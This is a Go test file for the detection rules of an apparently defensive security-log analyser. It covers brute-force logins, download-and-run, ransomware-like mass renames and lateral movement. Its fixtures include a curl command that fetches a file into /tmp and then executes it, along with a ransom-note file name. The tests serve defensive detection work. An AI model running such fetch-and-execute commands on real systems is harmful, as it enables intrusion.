package detect

import (
	"fmt"
	"testing"
	"time"

	"github.com/Vasant18/inquest/event"
	"github.com/Vasant18/inquest/graph"
)

func TestARuleThatFiresTooOftenIsCutInARun(t *testing.T) {
	b := newTB(t)
	for i := 0; i < 5; i++ {
		ip := fmt.Sprintf("198.51.100.%d", 10+i)
		at := h(30) + time.Duration(i)*time.Hour
		for j := 0; j < 12; j++ {
			b.add(at+time.Duration(j)*5*time.Second, event.AuthFail, event.Event{User: "root", SrcIP: ip, Attrs: kv{"service": "sshd"}})
		}
		b.add(at+2*time.Minute, event.AuthOK, event.Event{User: "deploy", SrcIP: ip, Attrs: kv{"service": "sshd"}})
	}
	fs := only(b.run(Config{MaxFindings: 3}), "brute-force-then-login")
	notes := 0
	for _, f := range fs {
		if f.Attrs["limited"] == "yes" {
			notes++
			if f.Attrs["dropped"] != "2" {
				t.Errorf("%+v", f.Attrs)
			}
		}
	}
	if len(fs) != 4 || notes != 1 {
		t.Fatalf("%d findings, %d notes", len(fs), notes)
	}
	if fs := only(b.run(Config{MaxFindings: 5}), "brute-force-then-login"); len(fs) != 5 {
		t.Fatalf("%d", len(fs))
	}
}

func TestBruteForceFindsTheFirstSuccessOnEachHostWithinReach(t *testing.T) {
	b := newTB(t)
	at := h(30)
	for j := 0; j < 12; j++ {
		b.add(at+time.Duration(j)*10*time.Second, event.AuthFail, event.Event{User: "root", SrcIP: "198.51.100.7", Attrs: kv{"service": "sshd"}})
	}
	// reached is the tenth failure, at +90s; the burst ends at +110s.
	ok := func(d time.Duration, host, user string) {
		b.add(at+d, event.AuthOK, event.Event{Host: host, User: user, SrcIP: "198.51.100.7", Attrs: kv{"service": "sshd"}})
	}
	ok(30*time.Second, "web1", "early")                  // before the burst was reached: not a login that followed it
	ok(90*time.Second, "web1", "first")                  // the first success once reached
	ok(5*time.Minute, "web1", "second")                  // later on the same host: not another finding
	ok(3*time.Minute, "db1", "other")                    // another host: its own finding
	ok(110*time.Second+time.Hour, "app1", "edge")        // exactly an hour after the burst ended: inside
	ok(110*time.Second+time.Hour+time.Second, "x1", "l") // one second later: outside
	evs := append([]event.Event(nil), b.evs...)
	event.Sort(evs)
	fs := newStressRun(evs).bruteForce()
	got := map[string]string{}
	var order []string
	for _, f := range fs {
		got[f.Host] = f.Attrs["user"]
		order = append(order, f.Host)
	}
	if len(fs) != 3 || got["web1"] != "first" || got["db1"] != "other" || got["app1"] != "edge" {
		t.Fatalf("%v", got)
	}
	if order[0] != "web1" || order[1] != "db1" || order[2] != "app1" {
		t.Fatalf("findings follow the order of the logins: %v", order)
	}
}

func TestDownloadAndRunWindowAndOrder(t *testing.T) {
	run := func(download, chmod, exec time.Duration) []Finding {
		b := newTB(t)
		b.add(h(30)+download, event.Exec, event.Event{PID: 10, Exe: "/usr/bin/curl", Cmd: "curl -o /tmp/x https://203.0.113.9/x"})
		if chmod != 0 {
			b.add(h(30)+chmod, event.FileChmod, event.Event{PID: 11, Path: "/tmp/x", Attrs: kv{"mode": "0755"}})
		}
		b.add(h(30)+exec, event.Exec, event.Event{PID: 12, Exe: "/tmp/x", Cmd: "/tmp/x"})
		return only(b.run(), "download-and-run")
	}
	if got := run(0, 0, 30*time.Minute); len(got) != 1 {
		t.Error("a run exactly thirty minutes after the download is inside the window")
	}
	if got := run(0, 0, 30*time.Minute+time.Second); len(got) != 0 {
		t.Error("a run after the window is not")
	}
	if got := run(time.Minute, 0, 0); len(got) != 0 {
		t.Error("a run before the download is not")
	}
	if got := run(0, time.Minute, 2*time.Minute); len(got) != 1 || got[0].Count != 3 {
		t.Errorf("a chmod between the download and the run is evidence: %+v", got)
	}
	if got := run(time.Minute, 30*time.Second, 2*time.Minute); len(got) != 1 || got[0].Count != 2 {
		t.Errorf("a chmod before the download is not: %+v", got)
	}
	if got := run(0, 3*time.Minute, 2*time.Minute); len(got) != 1 || got[0].Count != 2 {
		t.Errorf("a chmod after the run is not: %+v", got)
	}
}

// burstOfRenames adds n renames to new extensions by one program in half a minute.
func burstOfRenames(b *tb, at time.Duration, n int, prefix string) {
	for i := 0; i < n; i++ {
		b.add(at+time.Duration(i)*30*time.Second/time.Duration(n), event.FileRename, event.Event{PID: 7, Exe: "/tmp/enc", Path: fmt.Sprintf("/srv/%s%d", prefix, i), NewPath: fmt.Sprintf("/srv/%s%d.locked", prefix, i)})
	}
}

func TestAProgramIsReportedForAtMostTwoHundredBursts(t *testing.T) {
	for bursts, wantCut := range map[int]bool{200: false, 201: true} {
		b := newTB(t)
		for i := 0; i < bursts; i++ {
			burstOfRenames(b, h(30)+time.Duration(i)*10*time.Minute, 60, fmt.Sprint(i, "-"))
		}
		fs := only(b.run(), "mass-file-change")
		cut := 0
		for _, f := range fs {
			if f.Attrs["limited"] == "yes" {
				cut++
				if f.Severity != Low || f.Strong() || f.Attrs["bursts_skipped"] != "1" {
					t.Errorf("%+v", f)
				}
			}
		}
		if (cut == 1) != wantCut || len(fs) != min(bursts, 200)+cut {
			t.Errorf("%d bursts: %d findings, %d cuts", bursts, len(fs), cut)
		}
	}
}

func TestABurstKeepsItsCountsAndItsEnds(t *testing.T) {
	b := newTB(t)
	at := h(30)
	b.add(at, event.FileCreate, event.Event{PID: 7, Exe: "/tmp/enc", Path: "/srv/HOW_TO_DECRYPT.txt"})
	for i := 0; i < 400; i++ {
		kind := event.FileRename
		e := event.Event{PID: 7, Exe: "/tmp/enc", Path: fmt.Sprintf("/srv/f%d", i), NewPath: fmt.Sprintf("/srv/f%d.locked", i)}
		if i%4 == 3 {
			kind, e = event.FileDelete, event.Event{PID: 7, Exe: "/tmp/enc", Path: fmt.Sprintf("/srv/g%d", i)}
		}
		b.add(at+time.Second+time.Duration(i)*50*time.Millisecond, kind, e)
	}
	fs := only(b.run(), "mass-file-change")
	if len(fs) != 1 {
		t.Fatalf("%d findings", len(fs))
	}
	f := fs[0]
	if f.Count != 401 || f.Attrs["renamed"] != "300" || f.Attrs["notes"] != "1" || f.Attrs["deleted"] != "100" || f.Severity != Critical {
		t.Fatalf("%d, %+v", f.Count, f.Attrs)
	}
	if len(f.Events) != MaxEvents || f.Events[0] != "e00000" || f.Events[MaxEvents-1] != "e00400" || f.Events[MaxEvents/2-1] != fmt.Sprintf("e%05d", MaxEvents/2-1) || f.Events[MaxEvents/2] != fmt.Sprintf("e%05d", 400-MaxEvents/2+1) {
		t.Fatalf("the first and last %d are kept: %v ... %v", MaxEvents/2, f.Events[:3], f.Events[MaxEvents-3:])
	}
}

func TestDownloadAndRunCountsEveryDownloadInTheWindow(t *testing.T) {
	b := newTB(t)
	for i := 0; i < 80; i++ {
		b.add(h(30)+time.Duration(i)*time.Second, event.Exec, event.Event{PID: 10 + i, Exe: "/usr/bin/curl", Cmd: "curl -o /tmp/x https://203.0.113.9/x"})
	}
	b.add(h(30)+90*time.Second, event.Exec, event.Event{PID: 500, Exe: "/tmp/x", Cmd: "/tmp/x"})
	fs := only(b.run(), "download-and-run")
	if len(fs) != 1 || fs[0].Count != 81 || len(fs[0].Events) != MaxEvents {
		t.Fatalf("%d findings: %+v", len(fs), fs)
	}
}

func finding(rule string, sev Severity, host string, at time.Duration, id string) Finding {
	return Finding{Rule: rule, Severity: sev, Stage: Execution, Technique: "T1", Host: host, Confidence: 0.9, First: t0.Add(at), Last: t0.Add(at + time.Second), Events: []string{id, id + "b"}}
}

func reportOf(max int, fs ...Finding) (listed map[string]bool, notes []Finding) {
	r := &run{cfg: Config{MaxFindings: max}.withDefaults()}
	listed = map[string]bool{}
	for _, f := range r.report(fs) {
		if f.Attrs["limited"] == "yes" {
			notes = append(notes, f)
			continue
		}
		listed[f.Events[0]] = true
	}
	return listed, notes
}

func TestAReportKeepsTheStrongestAndSaysWhatItLeftOut(t *testing.T) {
	old := maxHostsKept
	maxHostsKept = 0
	defer func() { maxHostsKept = old }()
	fs := []Finding{
		finding("x", Low, "h1", 0, "a"), finding("x", High, "h1", 5*time.Hour, "b"), finding("x", Medium, "h1", time.Hour, "c"),
		finding("x", High, "h1", time.Hour, "d"), finding("x", Low, "h1", 2*time.Hour, "e"), finding("x", Critical, "h1", 9*time.Hour, "f"),
	}
	listed, notes := reportOf(2, fs...)
	// Two strongest (f, then the earlier of the Highs), and the earliest of the rule though it is the weakest.
	for id, want := range map[string]bool{"f": true, "d": true, "a": true, "b": false, "c": false, "e": false} {
		if listed[id] != want {
			t.Errorf("finding %s listed: %v", id, listed[id])
		}
	}
	if len(notes) != 1 || notes[0].Severity != Low || notes[0].Strong() || notes[0].Attrs["dropped"] != "3" || notes[0].Count != 3 || notes[0].Rule != "x" || notes[0].ID == "" {
		t.Fatalf("%+v", notes)
	}
	// Exactly the limit is not a flood.
	if _, notes := reportOf(6, fs...); len(notes) != 0 {
		t.Error("six findings under a limit of six")
	}
	if listed, notes := reportOf(3, fs...); len(notes) != 1 || notes[0].Attrs["dropped"] != "2" || !listed["a"] || !listed["f"] {
		t.Errorf("a limit of three: %+v", notes)
	}
}

func TestAReportKeepsTheFirstFindingOfEveryHostAndItsFirstStrongOne(t *testing.T) {
	fs := []Finding{
		// h1 begins with a weak finding, and its first strong one is later than many strong ones elsewhere.
		finding("x", Low, "h1", 0, "w1"), finding("x", High, "h1", 10*time.Hour, "s1"),
		finding("x", High, "h2", time.Hour, "a"), finding("x", High, "h3", 2*time.Hour, "b"), finding("x", High, "h4", 3*time.Hour, "c"),
		finding("x", Low, "h5", 4*time.Hour, "w5"),
		// A note about a limit is not a host's first finding.
		{Rule: "x", Severity: Low, Host: "h6", First: t0.Add(30 * time.Minute), Last: t0.Add(31 * time.Minute), Confidence: 1, Events: []string{"note"}, Attrs: map[string]string{"limited": "yes"}},
		finding("x", Low, "h6", 20*time.Hour, "w6"),
	}
	listed, _ := reportOf(1, fs...)
	for id, want := range map[string]bool{"w1": true, "s1": true, "w5": true, "w6": true, "a": true} {
		if listed[id] != want {
			t.Errorf("%s listed: %v", id, listed[id])
		}
	}
	// A report adds findings for at most maxHostsKept hosts, in name order.
	old := maxHostsKept
	maxHostsKept = 2
	defer func() { maxHostsKept = old }()
	listed, _ = reportOf(1, fs...)
	if !listed["w1"] || !listed["s1"] || listed["w5"] || listed["w6"] {
		t.Errorf("only the first two hosts get one each: %v", listed)
	}
}

// A flood of the rule that marks the host as compromised, earlier than the
// real attack, so that the report's cap leaves the real finding out.
func TestLateralMovementReadsEveryFindingNotTheReport(t *testing.T) {
	old := maxHostsKept
	maxHostsKept = 0 // the report may not rescue the finding by keeping a host's first
	defer func() { maxHostsKept = old }()
	b := newTB(t)
	for i := 0; i < 20; i++ {
		ip := fmt.Sprintf("198.51.100.%d", 100+i)
		at := h(26) + time.Duration(i)*time.Minute
		for j := 0; j < 12; j++ {
			b.add(at+time.Duration(j)*time.Second, event.AuthFail, event.Event{Host: "app1", User: "root", SrcIP: ip, Attrs: kv{"service": "sshd"}})
		}
		b.add(at+30*time.Second, event.AuthOK, event.Event{Host: "app1", User: "deploy", SrcIP: ip, Attrs: kv{"service": "sshd"}})
	}
	// The real attack on web1, later, then a hop to db1.
	for j := 0; j < 12; j++ {
		b.add(h(30)+time.Duration(j)*time.Second, event.AuthFail, event.Event{User: "root", SrcIP: "198.51.100.7", Attrs: kv{"service": "sshd"}})
	}
	b.add(h(30)+2*time.Minute, event.AuthOK, event.Event{User: "deploy", SrcIP: "198.51.100.7", PID: 1240, Attrs: kv{"service": "sshd"}})
	b.add(h(31), event.NetConn, event.Event{SrcIP: "10.0.0.11", DstIP: "10.0.0.12", DstPort: 22, Attrs: kv{"direction": "out"}})
	b.add(h(31)+time.Second, event.AuthOK, event.Event{Host: "db1", User: "deploy", SrcIP: "10.0.0.11", PID: 77, Attrs: kv{"service": "sshd"}})
	evs := append([]event.Event(nil), b.evs...)
	evs = append(evs, event.Event{ID: "pad0", Time: t0, Kind: event.BackupSnapshot, Host: "pad"}, event.Event{ID: "pad1", Time: t0.Add(h(72)), Kind: event.BackupSnapshot, Host: "pad"})
	event.Sort(evs)
	an := Analyse(Input{Events: evs, Graph: graph.Build(evs, hosts), Config: Config{MaxFindings: 5}})
	web1 := 0
	for _, f := range an.Reported {
		if f.Rule == "brute-force-then-login" && f.Host == "web1" {
			web1++
		}
	}
	if web1 != 0 {
		t.Fatal("the flood should have capped the real brute-force finding out of the report")
	}
	if len(only(an.All, "brute-force-then-login")) != 21 || len(only(an.All, "lateral-movement")) != 1 || len(only(an.Reported, "lateral-movement")) != 1 {
		t.Fatalf("%d brute-force findings, %d lateral moves for analysis, %d in the report", len(only(an.All, "brute-force-then-login")), len(only(an.All, "lateral-movement")), len(only(an.Reported, "lateral-movement")))
	}
}
